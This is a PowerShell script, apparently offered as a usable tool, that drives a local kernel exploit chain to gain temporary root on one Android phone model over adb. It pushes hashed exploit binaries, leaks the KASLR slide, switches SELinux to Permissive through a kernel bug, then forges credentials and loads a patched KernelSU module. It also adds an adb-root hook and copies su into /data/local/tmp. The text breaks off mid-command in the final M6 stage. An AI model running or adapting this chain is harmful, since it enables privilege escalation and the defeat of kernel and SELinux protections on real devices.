# ============================================================================
#  PMX110 PC 端临时 Root 注入（复刻 KozRoot App 的 98260 链路，无需安装 App）
#  作者：Kgb玉米 / Kozmiztar
#  依据：KozRoot v1.99.6.5 源码（RootEngine / Chain98260 / KernelTarget /
#        RootManager / assets/98/*）与 App 成功运行日志
#  关键点（与 App 完全一致）：
#    * 按内核选择 KernelTarget：旧内核(gf957accaf563/ab15926176) 或
#      新内核(g7fcbffcad3e1/ab16353812)，资产后缀 "" / "-new"
#    * ksu-base.ko 必须使用 variantAsset() 后的文件（-new 内核用 *-new.ko）
#    * 写 manager_cert（APK v2/v3 证书 size+sha256），供 root_stage 注册管理器
#    * 设备端 pm install 安装管理器（ColorOS 17 会卡 adb install 新包）
#  免责：仅供个人设备学习/研究；作者不对任何损失负责；风险自负。
# ============================================================================
<#
.SYNOPSIS
    用 PC 的 USB adb 直接完成临时 root 注入（KozRoot 98260 链路，不需要 App/无线配对）。
.DESCRIPTION
    阶段：
      1) 校验设备/内核，确定 KernelTarget（决定 -new 资产）
      2) 从 KozRoot APK 解出资产并做 SHA-256 校验
      3) 清理 /data/local/tmp，推送 veil / onekey 载荷 / 管理器套件
      4) 写 manager_type / manager_pkg / manager_ver / manager_cert / 修复通道
      5) 设备端 pm install 管理器并确认版本
      6) veil 探 KASLR slide
      7) M4：零写 selinux_state → Permissive
      8) M6：dual 凭据伪造 → root → patch 并加载 KSU LKM → root_stage
      9) 校验 root_stage.ok / kernelsu 模块 / su -c id
.PARAMETER MaxStage
    payload：只推送载荷并安装管理器
    slide  ：额外做 veil 探针
    all    ：完整执行（默认）；chain 同 all（兼容旧名）
.PARAMETER Manager
    ksunext|ksu|sukisu|fina|baka（默认 ksu 官方 KernelSU）
#>
[CmdletBinding()]
param(
    [string]$Adb = "adb",
    [string]$Serial = "",
    [string]$ApkPath = "",
    [ValidateSet("ksunext","ksu","sukisu","fina","baka")]
    [string]$Manager = "ksu",
    [ValidateSet("payload","slide","chain","all")]
    [string]$MaxStage = "all",
    [switch]$SkipManagerInstall,
    [int]$SlideTimeoutSec = 40,
    [int]$M4TimeoutSec = 300,
    [int]$M6TimeoutSec = 360,
    [int]$WaitAdbRootSec = 600
)

$ErrorActionPreference = "Stop"

# ---------- 路径 ----------
$ScriptDir = $PSScriptRoot
if (-not $ScriptDir) { $ScriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path }
$RepoRoot = Split-Path $ScriptDir -Parent
$WorkDir = Join-Path $ScriptDir "dumps\pcroot_work"
if (-not (Test-Path $WorkDir)) { New-Item -ItemType Directory -Force -Path $WorkDir | Out-Null }

if ($Adb -eq "adb") {
    foreach ($cand in @((Join-Path $ScriptDir "platform-tools\adb.exe"), (Join-Path $ScriptDir "tools\platform-tools\adb.exe"))) {
        if (Test-Path $cand) { $Adb = $cand; break }
    }
}
$script:AdbPrefix = @()
if ($Serial -ne "") { $script:AdbPrefix = @("-s", $Serial) }

# ---------- 输出 ----------
function Log($m)  { Write-Host ("[pcroot] " + $m) -ForegroundColor Cyan }
function Ok($m)   { Write-Host ("[ok] " + $m) -ForegroundColor Green }
function Warn($m) { Write-Host ("[warn] " + $m) -ForegroundColor Yellow }
function Fail($m) { Write-Host ("[fail] " + $m) -ForegroundColor Red; throw $m }

# ---------- adb 封装（ProcessStartInfo 直调，避免 PS 终止错误掐断 adb） ----------
function Quote-Arg([string]$a) {
    if ($null -eq $a) { $a = "" }
    if ($a -match '[\s"]' -or $a -eq "") { return ('"' + ($a -replace '"', '\"') + '"') }
    return $a
}
function Invoke-Adb([string[]]$argsArr) {
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $Adb
    $psi.Arguments = (((@($script:AdbPrefix) + $argsArr) | ForEach-Object { Quote-Arg $_ }) -join " ")
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $p = New-Object System.Diagnostics.Process
    $p.StartInfo = $psi
    $null = $p.Start()
    $out = $p.StandardOutput.ReadToEnd()
    $err = $p.StandardError.ReadToEnd()
    $p.WaitForExit()
    $txt = $out.Trim(); $errTxt = $err.Trim()
    if ($errTxt -ne "") { $txt = $txt + " | " + $errTxt }
    return @{ ok = ($p.ExitCode -eq 0); out = $out.Trim(); err = $errTxt; text = $txt }
}
function AdbExec([string[]]$argsArr) { return (Invoke-Adb $argsArr) }
function Sh([string]$cmd) {
    $r = Invoke-Adb @("shell", $cmd)
    if ($r.out -ne "") { return $r.out }
    return $r.err
}
function Wait-Device([int]$sec = 30) {
    $deadline = (Get-Date).AddSeconds($sec)
    while ((Get-Date) -lt $deadline) {
        $r = Invoke-Adb @("devices")
        if ($r.out -match "(?m)^[0-9A-Za-z]+\s+device\s*$") { if ($Serial -eq "" -and ([regex]::Matches($r.out, "(?m)^[0-9A-Za-z]+\s+device\s*$")).Count -gt 1) { Fail "检测到多台设备，请用 -Serial <序列号> 指定目标（序列号可用 adb devices 查看）" }; return $true }
        Start-Sleep -Seconds 2
    }
    return $false
}
function Wait-BootReady([int]$sec = 300) {
    # 轻量等待：boot_completed=1 + bootanim stopped，仅再等 3s（负载等待放到执行漏洞前）
    $deadline = (Get-Date).AddSeconds($sec)
    while ((Get-Date) -lt $deadline) {
        if (-not (Wait-Device 10)) { continue }
        $bc = (Sh "getprop sys.boot_completed").Trim()
        $anim = (Sh "getprop init.svc.bootanim").Trim()
        if ($bc -eq "1" -and ($anim -eq "stopped" -or $anim -eq "")) { Start-Sleep -Seconds 3; return $true }
        Start-Sleep -Seconds 5
    }
    return $false
}
function Wait-SystemSettle([int]$maxLoadWaitSec = 20) {
    # 执行漏洞前的稳定等待：固定 10s + 等 1 分钟负载 < 12（最多再等 20s）+ 2s
    Start-Sleep -Seconds 10
    $deadline = (Get-Date).AddSeconds($maxLoadWaitSec)
    while ((Get-Date) -lt $deadline) {
        $load = ""
        try { $load = (Sh "cat /proc/loadavg 2>/dev/null").Trim() } catch { }
        $v = 0.0
        if ($load -match "^([0-9.]+)") { $v = [double]$Matches[1] }
        if ($load -ne "" -and $v -lt 12.0) { break }
        Start-Sleep -Seconds 5
    }
    Start-Sleep -Seconds 2
}
function Push([string]$local, [string]$remote) {
    if (-not (Test-Path $local)) { Fail ("本地文件不存在: " + $local) }
    $localSize = (Get-Item $local).Length
    $dir = ($remote -replace "/[^/]+$", "")
    for ($try = 1; $try -le 3; $try++) {
        $null = Sh ("mkdir -p " + $dir)
        $r = Invoke-Adb @("push", $local, $remote)
        Start-Sleep -Milliseconds 200
        $remoteSize = (Sh ("stat -c %s " + $remote + " 2>/dev/null")).Trim()
        if ($remoteSize -eq "$localSize") { Log ("推送 OK: " + $remote + " (" + $localSize + "B)"); return }
        Warn ("推送校验失败(" + $try + "/3): " + $remote + " remote=" + $remoteSize + " local=" + $localSize + " :: " + $r.text)
        Start-Sleep -Seconds 1
    }
    Fail ("adb push 反复失败: " + $local + " -> " + $remote)
}
function RunSh([string]$name, [string]$content, [switch]$Quiet) {
    $path = Join-Path $WorkDir $name
    [System.IO.File]::WriteAllText($path, ($content -replace "`r`n", "`n"), (New-Object System.Text.UTF8Encoding($false)))
    $remote = "/data/local/tmp/" + $name
    Push $path $remote
    $null = Sh ("chmod 755 " + $remote)
    $out = Sh ("sh " + $remote)
    if (-not $Quiet) { Log ("运行 " + $name + " -> " + ($out -replace "`n", " ; ")) }
    return $out
}
function Sha256([string]$path) {
    $sha = [System.Security.Cryptography.SHA256]::Create()
    try { $fs = [System.IO.File]::OpenRead($path); $h = $sha.ComputeHash($fs) } finally { if ($fs) { $fs.Dispose() }; $sha.Dispose() }
    return ((($h | ForEach-Object { $_.ToString("x2") }) -join ""))
}

# ---------- APK 证书提取（v2/v3 签名块；输出 "size sha256"） ----------
function Get-ApkCertInfo([string]$apk) {
    try {
        $d = [System.IO.File]::ReadAllBytes($apk)
        $eocd = -1
        $min = [Math]::Max(0, $d.Length - 22 - 65535)
        for ($i = $d.Length - 22; $i -ge $min; $i--) {
            if ($d[$i] -eq 0x50 -and $d[$i+1] -eq 0x4B -and $d[$i+2] -eq 0x05 -and $d[$i+3] -eq 0x06) { $eocd = $i; break }
        }
        if ($eocd -lt 0) { return $null }
        $cdOff = [int][BitConverter]::ToUInt32($d, $eocd + 16)
        $magicPos = $cdOff - 16
        if ($magicPos -lt 0) { return $null }
        $magic = [System.Text.Encoding]::ASCII.GetString($d, $magicPos, 16)
        if ($magic -ne "APK Sig Block 42") { return $null }
        $size = [int][BitConverter]::ToUInt64($d, $magicPos - 8)
        $off = ([int]($cdOff - $size - 8)) + 8
        $end = $magicPos - 8
        while ($off -lt $end) {
            $plen = [int][BitConverter]::ToUInt64($d, $off)
            $pairId = [BitConverter]::ToUInt32($d, $off + 8)
            if ($pairId -eq 0x7109871a -or $pairId -eq 0xf05368c0) {
                # value: u32 signersLen, signer: u32 signerLen, u32 signedDataLen, signedData{u32 digestsLen,...; u32 certsLen; certs}
                $q = $off + 12
                $q += 4                                       # signersLen
                $q += 4                                       # signerLen
                $sdLen = [int][BitConverter]::ToUInt32($d, $q); $q += 4
                $sd = $q
                $dl = [int][BitConverter]::ToUInt32($d, $sd)
                $r = $sd + 4 + $dl
                $clen = [int][BitConverter]::ToUInt32($d, $r); $r += 4
                $cLen = [int][BitConverter]::ToUInt32($d, $r); $r += 4
                $cert = New-Object byte[] $cLen
                [Array]::Copy($d, $r, $cert, 0, $cLen)
                $sha = [System.Security.Cryptography.SHA256]::Create()
                try { $h = $sha.ComputeHash($cert) } finally { $sha.Dispose() }
                $hex = (($h | ForEach-Object { $_.ToString("x2") }) -join "")
                return ("{0} {1}" -f $cLen, $hex)
            }
            $off += 8 + $plen
        }
        return $null
    } catch { return $null }
}

# ---------- 常量（与 App 源码一致） ----------
$T = "/data/local/tmp"
$O = "/data/local/tmp/onekey"
$W = "/data/local/tmp/koznroot"

$HASH_VEIL     = "4dec579dfe8d8d5a66b0cfb8e0c9908ca0c3bca7b8d8e0ece82361954fd24040"
$HASH_CORE_OLD = "7653c4dee426bd46e18802ff45377e768a2525d30163fc14669005a107985585"
$HASH_CORE_NEW = "e2aed2b7fdffa10176e3ef187ab1fb71f482e15aa51ca326799300abb7f5f28c"
$HASH_HELPER   = "e28cc56bbe17123c6aff45bab105de40227f755fa34f0e8bbaaff46172a454f7"
$HASH_STAGE    = "0bfd074a832188c8d35b1a1be404aa65212ed3aec27f30e35addee17305c9be7"
$HASH_WORKER   = "810e3c4dd2bb183a47d71a4ee0518079fa64f2dec029cc4eac50bed037c60567"
$HASH_LOADER   = "073e4e929cac7633183c86e0258fa294b20b2a3d0f681c240a05258c23a818f3"

$MGREGS = @{
    ksunext = @{ Id=0; Pkg="com.rifsxd.ksunext"; Ko="ksu-base.ko";       Ksud="ksud342";        Manager="manager.apk";        Stage="root_stage.sh";        Init=$null;          Ver="v3.4.2" }
    ksu     = @{ Id=1; Pkg="me.weishu.kernelsu"; Ko="ksu-base-ksu.ko";   Ksud="ksud-ksu";       Manager="manager-ksu.apk";    Stage="root_stage_ksu.sh";    Init="ksuinit-ksu";  Ver="v3.3.1" }
    sukisu  = @{ Id=2; Pkg="com.sukisu.ultra";   Ko="ksu-base-sukisu.ko"; Ksud="ksud-sukisu";    Manager="manager-sukisu.apk"; Stage="root_stage_sukisu.sh"; Init="ksuinit-sukisu";Ver="v4.3.0" }
    fina    = @{ Id=3; Pkg="me.yuki.fina";       Ko="ksu-base-fina.ko";   Ksud="ksud-fina";      Manager="manager-fina.apk";   Stage="root_stage_fina.sh";   Init=$null;          Ver="v1.3.2" }
    baka    = @{ Id=4; Pkg="com.resukisu.resukisu"; Ko="ksu-base-baka.ko"; Ksud="ksud-baka";      Manager="manager-baka.apk";   Stage="root_stage_baka.sh";   Init=$null;          Ver="v1.3.2" }
}

function Variant-Asset([string]$name, [string]$sfx) {
    if ($sfx -eq "" -or $name -eq "") { return $name }
    $dot = $name.LastIndexOf(".")
    if ($dot -lt 0) { return $name + $sfx }
    return $name.Substring(0, $dot) + $sfx + $name.Substring($dot)
}

# ---------- 1. 设备 / 内核 ----------
Log "检查设备 / adb / 内核 ..."
if (-not (Wait-Device 30)) { Fail "adb 找不到设备（请开启 USB 调试并允许调试授权）" }
Log ("adb: " + $Adb)
$model  = (Sh "getprop ro.product.model").Trim()
$device = (Sh "getprop ro.product.device").Trim()
$kernel = (Sh "uname -r").Trim()
$build  = (Sh "getprop ro.build.display.id").Trim()
Log ("设备: " + $model + " / " + $device + "  固件: " + $build)
Log ("内核: " + $kernel)
if (-not (($model -match "PMX110") -or ($device -match "OP659FL1"))) { Fail ("机型不匹配（当前 " + $model + "/" + $device + "）") }

$targetName = ""; $sfx = ""; $coreAsset = ""; $anchor = ""; $coreHash = ""
if ($kernel -match "gf957accaf563|ab15926176") {
    $targetName = "旧内核 OLD"; $sfx = ""; $coreAsset = "98/pc98260"; $anchor = "ffffffc08020f904"; $coreHash = $HASH_CORE_OLD
} elseif ($kernel -match "g7fcbffcad3e1|ab16353812") {
    $targetName = "新内核 NEW"; $sfx = "-new"; $coreAsset = "98/pc98260-new"; $anchor = "ffffffc080215638"; $coreHash = $HASH_CORE_NEW
} else {
    Fail ("该内核不在本链路支持范围（" + $kernel + "）。17.0.2.301 新内核请用 KozRoot301。")
}
Log ("内核判定: " + $targetName + "（资产后缀 '" + $sfx + "'）")
Log "等待系统开机就绪（boot_completed + bootanim stopped，轻量等待）..."
if (-not (Wait-BootReady 300)) { Fail "等待开机就绪超时（请确认手机已停在桌面/无优化）" }
Ok "系统已就绪"

# ---------- 2. 载荷来源（payload 优先；缺失时回退 APK） ----------
$mgr = $MGREGS[$Manager]
$koAsset = Variant-Asset $mgr.Ko $sfx
$want = @{}
foreach ($a in @("98/veil", $coreAsset, "98/exec_helper", "98/root_stage_m6.sh", "98/repair_worker.sh", "98/koz_loader",
                 ("exploit_direct" + $sfx), $koAsset, $mgr.Ksud, $mgr.Manager, $mgr.Stage)) {
    if ($a -ne "") { $want[$a] = $true }
}
if ($mgr.Init) { $want[$mgr.Init] = $true }

$extract = Join-Path $WorkDir "assets"
if (Test-Path $extract) { Remove-Item $extract -Recurse -Force }
New-Item -ItemType Directory -Force -Path $extract | Out-Null
Add-Type -AssemblyName System.IO.Compression.FileSystem

# 3a) 随包载荷（payload 目录 + SHA256SUMS 清单校验）
$payloadDir = Join-Path $ScriptDir "payload"
if (Test-Path $payloadDir) {
    $sumFile = Join-Path $payloadDir "SHA256SUMS.txt"
    if (Test-Path $sumFile) {
        foreach ($line in (Get-Content $sumFile -Encoding UTF8)) {
            if ($line -match "^\s*([0-9a-fA-F]{64})\s+\*?(.+?)\s*$") {
                $exp = $Matches[1].ToLower(); $rel = $Matches[2].Trim()
                $fp = Join-Path $payloadDir ($rel -replace "/", "\")
                if (-not (Test-Path $fp)) { Fail ("payload 清单文件缺失: " + $rel + "（请重新解压工具包）") }
                $h = Sha256 $fp
                if ($h -ne $exp) { Fail ("payload 校验失败: " + $rel + "（文件损坏，请重新解压工具包）") }
            }
        }
        Ok "payload 清单校验通过"
    }
    foreach ($a in @($want.Keys)) {
        $cands = @(
            (Join-Path $payloadDir ($a -replace "/", "\")),
            (Join-Path $payloadDir ("managers\" + (Split-Path $a -Leaf)))
        )
        foreach ($cand in $cands) {
            if (Test-Path $cand) {
                $outPath = Join-Path $extract ($a -replace "/", "\")
                $parent = Split-Path $outPath -Parent
                if (-not (Test-Path $parent)) { New-Item -ItemType Directory -Force -Path $parent | Out-Null }
                Copy-Item $cand $outPath -Force
                $want.Remove($a)
                break
            }
        }
    }
    if ($want.Count -gt 0) { Log ("payload 未包含: " + (@($want.Keys) -join ", ") + "，尝试从 KozRoot APK 解包 ...") }
}

# 3b) 回退：从 KozRoot APK 解包剩余资产（例如 payload 未带的其它管理器）
if ($want.Count -gt 0) {
    if ($ApkPath -eq "") {
        foreach ($dir in @((Join-Path $ScriptDir "apk"), $ScriptDir, (Join-Path $env:USERPROFILE "Downloads"))) {
            if (-not (Test-Path $dir)) { continue }
            $c = @(Get-ChildItem -Path $dir -Filter "*KozRoot-v1.99.6.5*.apk" -File -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending)
            if ($c.Count -gt 0) { $ApkPath = $c[0].FullName; break }
        }
    }
    if (-not $ApkPath -or -not (Test-Path $ApkPath)) {
        Fail ("缺少载荷: " + (@($want.Keys) -join ", ") + "；精简包只带官方 KernelSU 管理器，如需其他管理器请用 -ApkPath 指定 KozRoot APK")
    }
    Log ("使用 APK 解包: " + $ApkPath)
    $zip = [System.IO.Compression.ZipFile]::OpenRead($ApkPath)
    try {
        foreach ($entry in $zip.Entries) {
            $keyName = $entry.FullName
            if ($keyName.StartsWith("assets/")) { $keyName = $keyName.Substring(7) }
            if (-not $want.ContainsKey($keyName)) { continue }
            $outPath = Join-Path $extract ($keyName -replace "/", "\")
            $parent = Split-Path $outPath -Parent
            if (-not (Test-Path $parent)) { New-Item -ItemType Directory -Force -Path $parent | Out-Null }
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($entry, $outPath, $true)
            $want.Remove($keyName)
        }
    } finally { $zip.Dispose() }
}
foreach ($miss in @($want.Keys)) { Fail ("缺少资产: " + $miss) }

# libadbroot 从管理器 APK 提取（98260 链路需要）
$mgrApkLocal = Join-Path $extract ($mgr.Manager -replace "/", "\")
if (Test-Path $mgrApkLocal) {
    $mz = [System.IO.Compression.ZipFile]::OpenRead($mgrApkLocal)
    try {
        $e = $mz.Entries | Where-Object { $_.FullName -eq "lib/arm64-v8a/libadbroot.so" } | Select-Object -First 1
        if ($e) {
            $dd = Join-Path $extract "extra"
            if (-not (Test-Path $dd)) { New-Item -ItemType Directory -Force -Path $dd | Out-Null }
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($e, (Join-Path $dd "libadbroot.so"), $true)
            Ok "已提取 libadbroot.so"
        } else { Warn "管理器 APK 无 libadbroot.so（跳过）" }
    } finally { $mz.Dispose() }
}

function CheckHash([string]$rel, [string]$expect, [string]$label) {
    $p = Join-Path $extract ($rel -replace "/", "\")
    if (-not (Test-Path $p)) { Fail ("缺少资产: " + $rel) }
    $h = Sha256 $p
    if ($h -ne $expect) { Fail ($label + " SHA-256 不匹配: " + $h + " != " + $expect) }
    Ok ($label + " 校验通过")
}
CheckHash "98/veil" $HASH_VEIL "veil"
CheckHash $coreAsset $coreHash "pc98260 载荷"
CheckHash "98/exec_helper" $HASH_HELPER "exec_helper"
CheckHash "98/root_stage_m6.sh" $HASH_STAGE "root_stage_m6.sh"
CheckHash "98/repair_worker.sh" $HASH_WORKER "repair_worker.sh"
CheckHash "98/koz_loader" $HASH_LOADER "koz_loader"
Ok ("ksu 模块使用变体资产: " + $koAsset)

# 给 onekey/root_stage.sh 追加 PC 钩子：收尾时自动尝试开启 KernelSU ADB Root
$stageLocal = Join-Path $extract "98\root_stage_m6.sh"
if (Test-Path $stageLocal) {
    $hook = @"

# --- pcroot hook: 尝试开启 KernelSU ADB Root（供电脑端 root shell 使用） ---
if [ -x /data/local/tmp/onekey/ksud342 ]; then
  # KernelSU 的 ADB Root 需要先关再开才会真正重启 adbd 生效
  /data/local/tmp/onekey/ksud342 feature set adb_root 0 2>&1
  echo "pcroot adb_root off rc=`$?"
  sleep 1
  /data/local/tmp/onekey/ksud342 feature set adb_root 1 2>&1
  echo "pcroot adb_root on rc=`$?"
fi
cp -f /data/adb/ksu/bin/su /data/local/tmp/su 2>/dev/null
chmod 755 /data/local/tmp/su 2>/dev/null
"@
    $txt = [System.IO.File]::ReadAllText($stageLocal)
    [System.IO.File]::WriteAllText($stageLocal, $txt + $hook, (New-Object System.Text.UTF8Encoding($false)))
    Log "已给 root_stage.sh 追加 adb_root hook"
}

# ---------- 4. 清理 + 推送 ----------
Log "清理 /data/local/tmp 残留 ..."
$clean = "rm -rf " + $O + " " + $W + " /data/local/tmp/exploit_direct /data/local/tmp/root_worker2 " +
 "/data/local/tmp/ksu_grant /data/local/tmp/su_forward /data/local/tmp/pmx_su " +
 "/data/local/tmp/root_stage.sh /data/local/tmp/ksu-base.ko /data/local/tmp/ksu-op3.ko " +
 "/data/local/tmp/ksud342 /data/local/tmp/manager.apk /data/local/tmp/.pmx110_payload " +
 "/data/local/tmp/.pmx110_route /data/local/tmp/onekey_dir /data/local/tmp/rkw_* " +
 "/data/local/tmp/perm.out /data/local/tmp/caps.out /data/local/tmp/fsuid.out " +
 "/data/local/tmp/su_test.out /data/local/tmp/root_stage_out.txt /data/local/tmp/root_stage.ok " +
 "/data/local/tmp/root_id.txt /data/local/tmp/dmesg_*.txt /data/local/tmp/pstore_*.txt " +
 "/data/local/tmp/veil /data/local/tmp/p98260 /data/local/tmp/root_agent.sh " +
 "/data/local/tmp/ksud_fina /data/local/tmp/ksu_fina.ko /data/local/tmp/ksu-pmx.ko " +
 "/data/local/tmp/pulse.log /data/local/tmp/ksu_stage2.sh /data/local/tmp/ksu2.log " +
 "/data/local/tmp/pc98260-root.sock /data/local/tmp/.r2_flank_page " +
 "/data/local/tmp/onekey/ksu-patch-*.ko /data/local/tmp/koznroot/ksu-patch-*.ko " +
 "/data/local/tmp/koznroot_repair_* /data/local/tmp/m5prog2.log /data/local/tmp/m6h-*.log " +
 "/data/local/tmp/koznroot_m4.log /data/local/tmp/koznroot_m6.log /data/local/tmp/koznroot_stage.log " +
 "/data/local/tmp/koztiming.log 2>/dev/null; mkdir -p " + $O + " " + $W
$null = RunSh "pcroot_clean.sh" $clean

Log "推送载荷 ..."
Push (Join-Path $extract "98\veil") ($T + "/veil")
Push (Join-Path $extract ($coreAsset -replace "/", "\")) ($O + "/pc98260")
Push (Join-Path $extract "98\exec_helper") ($O + "/exec_helper")
Push (Join-Path $extract "98\root_stage_m6.sh") ($O + "/root_stage.sh")
Push (Join-Path $extract "98\repair_worker.sh") ($O + "/repair_worker.sh")
Push (Join-Path $extract "98\koz_loader") ($O + "/koz_loader")
Push (Join-Path $extract ($koAsset -replace "/", "\")) ($O + "/ksu-base.ko")
Push (Join-Path $extract ($mgr.Ksud -replace "/", "\")) ($O + "/ksud342")
Push (Join-Path $extract ($mgr.Manager -replace "/", "\")) ($O + "/manager.apk")
if ($mgr.Init) { Push (Join-Path $extract ($mgr.Init -replace "/", "\")) ($O + "/ksuinit") }
$libad = Join-Path $extract "extra\libadbroot.so"
if (Test-Path $libad) { Push $libad ($O + "/libadbroot.so") }

Push (Join-Path $extract ($koAsset -replace "/", "\")) ($W + "/ksu-base.ko")
Push (Join-Path $extract ($mgr.Ksud -replace "/", "\")) ($W + "/ksud342")
Push (Join-Path $extract ($mgr.Stage -replace "/", "\")) ($W + "/root_stage.sh")
Push (Join-Path $extract ($mgr.Manager -replace "/", "\")) ($W + "/manager.apk")
if (Test-Path $libad) { Push $libad ($W + "/libadbroot.so") }
Push (Join-Path $extract ("exploit_direct" + $sfx)) ($W + "/exploit_direct")

$chmod = "chmod 755 " + $T + "/veil " + $O + "/pc98260 " + $O + "/exec_helper " + $O + "/root_stage.sh " +
 $O + "/ksud342 " + $O + "/koz_loader " + $W + "/root_stage.sh " + $W + "/ksud342 " + $W + "/exploit_direct; " +
 "chmod 644 " + $O + "/ksu-base.ko " + $W + "/ksu-base.ko"
if ($mgr.Init) { $chmod += "; chmod 755 " + $O + "/ksuinit" }
$null = RunSh "pcroot_chmod.sh" $chmod

# ---------- 5. 配置 / 修复通道 / manager_cert ----------
Log "写入管理器配置 / 修复通道 ..."
$certLine = Get-ApkCertInfo (Join-Path $extract ($mgr.Manager -replace "/", "\"))
if (-not $certLine) { Warn "未能从管理器 APK 提取 v2/v3 证书（root_stage 将回退 ksud get-sign）" }
$cfg = "printf '%s\n' '" + $mgr.Id + "' > " + $O + "/manager_type; " +
 "printf '%s\n' '" + $mgr.Pkg + "' > " + $O + "/manager_pkg.txt; " +
 "printf '%s\n' '" + $mgr.Ver + "' > " + $O + "/manager_ver.txt; " +
 "printf '%s\n' '2000' > " + $O + "/app_uid.txt; " +
 "printf '%s\n' 'com.KozOnekey' > " + $O + "/app_pkg.txt; " +
 "rm -f " + $O + "/companion_on " + $O + "/lateload_on 2>/dev/null; true"
if ($certLine) { $cfg += "; printf '%s\n' '" + $certLine + "' > " + $O + "/manager_cert" }
$null = RunSh "pcroot_cfg.sh" $cfg
if ($certLine) { Ok ("manager_cert = " + $certLine) }

$rd = $T + "/koznroot_repair_" + ([DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds())
$repair = "RD=" + $rd + "; mkdir -p `$RD; chmod 777 `$RD; " +
 "rm -f `$RD/repair.req `$RD/repair.result `$RD/repair.log 2>/dev/null; " +
 "touch `$RD/repair.result `$RD/repair.log; chmod 666 `$RD/repair.result `$RD/repair.log 2>/dev/null; " +
 "cp -f " + $O + "/repair_worker.sh `$RD/repair_worker.sh; chmod 755 `$RD/repair_worker.sh 2>/dev/null; " +
 "printf '%s' `$RD > " + $O + "/repair_dir; true"
$null = RunSh "pcroot_repair.sh" $repair
Log ("修复通道: " + $rd)

$checkSh = @'
#!/system/bin/sh
for f in pc98260 exec_helper root_stage.sh repair_worker.sh ksu-base.ko ksud342 manager_pkg.txt manager.apk manager_cert; do
  s=$(stat -c %s {O}/$f 2>/dev/null)
  if [ -z "$s" ] || [ "$s" = "0" ]; then echo "MISSING:$f"; else echo "OK:$f:$s"; fi
done
'@
$checkSh = $checkSh.Replace("{O}", $O)
$chkOut = RunSh "pcroot_check.sh" $checkSh
if ($chkOut -match "MISSING:") { Fail ("载荷自检失败: " + $chkOut) }

if ($MaxStage -eq "payload") { Ok "MaxStage=payload：载荷/管理器配置就绪，停止（未执行漏洞）"; return }

# ---------- 6. 安装管理器（设备端 pm install） ----------
if (-not $SkipManagerInstall) {
    Log ("安装/更新管理器: " + $mgr.Manager + "（设备端 pm install）")
    $pmOut = ""
    for ($i = 1; $i -le 3; $i++) {
        $null = Sh "input keyevent KEYCODE_WAKEUP; wm dismiss-keyguard 2>/dev/null"
        Start-Sleep -Seconds 1
        $pmOut = Sh ("timeout 240 pm install -r -g " + $O + "/manager.apk; echo RC=`$?")
        if ($pmOut -match "Success") { break }
        Warn ("管理器安装失败(第 " + $i + "/3 次): " + ($pmOut -replace "`n", " ; "))
        Warn "请把手机解锁并保持亮屏；若屏幕有『允许安装』/『USB 安装』提示请点允许。5 秒后重试 ..."
        Start-Sleep -Seconds 5
    }
    if ($pmOut -match "Success") { Ok "管理器安装完成" } else { Fail "管理器安装失败：请解锁手机屏幕并保持亮屏后重跑本脚本（ColorOS 锁屏时会拒绝安装新 App）" }
} else { Warn "已按 -SkipManagerInstall 跳过管理器安装" }
$pathOut = Sh ("pm path " + $mgr.Pkg)
if ($pathOut -match "package:") { Ok ("管理器已安装: " + $pathOut) } else { Warn ("未检测到管理器包 " + $mgr.Pkg) }

# ---------- 7. veil slide ----------
Log "veil 探测 KASLR slide ..."
$veilOut = Sh ("cd " + $T + " && timeout " + $SlideTimeoutSec + " ./veil 0x" + $anchor + " 2>&1")
Log ("veil: " + (($veilOut -split "`n") | Select-Object -Last 3 | Out-String).Trim())
$m = [regex]::Match($veilOut, "SLIDE=0x([0-9a-fA-F]+)")
if (-not $m.Success) { Fail ("veil 没有拿到 SLIDE（输出: " + $veilOut + "）") }
$slideHex = "0x" + $m.Groups[1].Value.ToLower()
$slideVal = [Convert]::ToInt64($m.Groups[1].Value, 16)
if (($slideVal -eq 0) -or (($slideVal -band 0x1fffff) -ne 0) -or ($slideVal -gt 0x10000000000)) { Fail ("slide 不合理: " + $slideHex) }
Ok ("slide = " + $slideHex)
if ($MaxStage -eq "slide") { Ok "MaxStage=slide：探针通过，停止（未执行漏洞）"; return }

Log "执行漏洞前等待系统稳定（固定 10s + 负载 < 12，最多 20s）..."
Wait-SystemSettle 20
Ok "系统已稳定"

# ---------- 8. M4 ----------
$common = " --timers 256 --hold-us 450 --hold-step 40 --groom 210 --reclaim-ms 15000"
if ((Sh "getenforce").Trim() -eq "Permissive") {
    Log "SELinux 已是 Permissive，跳过 M4"
} else {
    Log "M4 启动（零写 selinux_state）..."
    $m4 = "( cd " + $O + " && { trap '' HUP INT QUIT TERM PIPE ALRM USR1 USR2 TSTP TTIN TTOU; " +
          "exec setsid ./pc98260 --stage m4 --legacy --slide=" + $slideHex + " --helper " + $O + "/exec_helper " +
          "--attempts 4 --rounds 4 --keep" + $common + "; } ) > " + $T + "/koznroot_m4.log 2>&1 </dev/null & echo STARTED"
    $null = RunSh "pcroot_m4.sh" $m4
    $deadline = (Get-Date).AddSeconds($M4TimeoutSec); $last = ""
    while ((Get-Date) -lt $deadline) {
        $enf = (Sh "getenforce").Trim()
        if ($enf -eq "Permissive") { Ok "M4 完成：SELinux=Permissive"; break }
        if ($enf -match "no devices|offline") { Fail "设备掉线（M4 期间 panic？）" }
        $tail = (Sh ("tail -1 " + $T + "/koznroot_m4.log 2>/dev/null")).Trim()
        if ($tail -ne "" -and $tail -ne $last) { $last = $tail; Log ("m4: " + $tail) }
        Start-Sleep -Seconds 1
    }
    if ((Sh "getenforce").Trim() -ne "Permissive") {
        Fail ("M4 未在 " + $M4TimeoutSec + "s 内拿到 Permissive。m4.log: " + (Sh ("tail -30 " + $T + "/koznroot_m4.log 2>/dev/null")))
    }
    Start-Sleep -Milliseconds 600
}
Start-Sleep -Milliseconds 400

# ---------- 9. M6 ----------
Log "M6 启动（dual 凭据伪造 → root → patch/加载 KSU LKM → root_stage）..."
$m6 = "( cd " + $O + " && { trap '' HUP INT QUIT TERM PIPE ALRM USR1 USR2 TSTP TTIN TTOU; " +
      "exec setsid ./pc98260 --stage m6 --dual --legacy --slide=" + $slideHex + " --helper " + $O + "/exec_helper " +
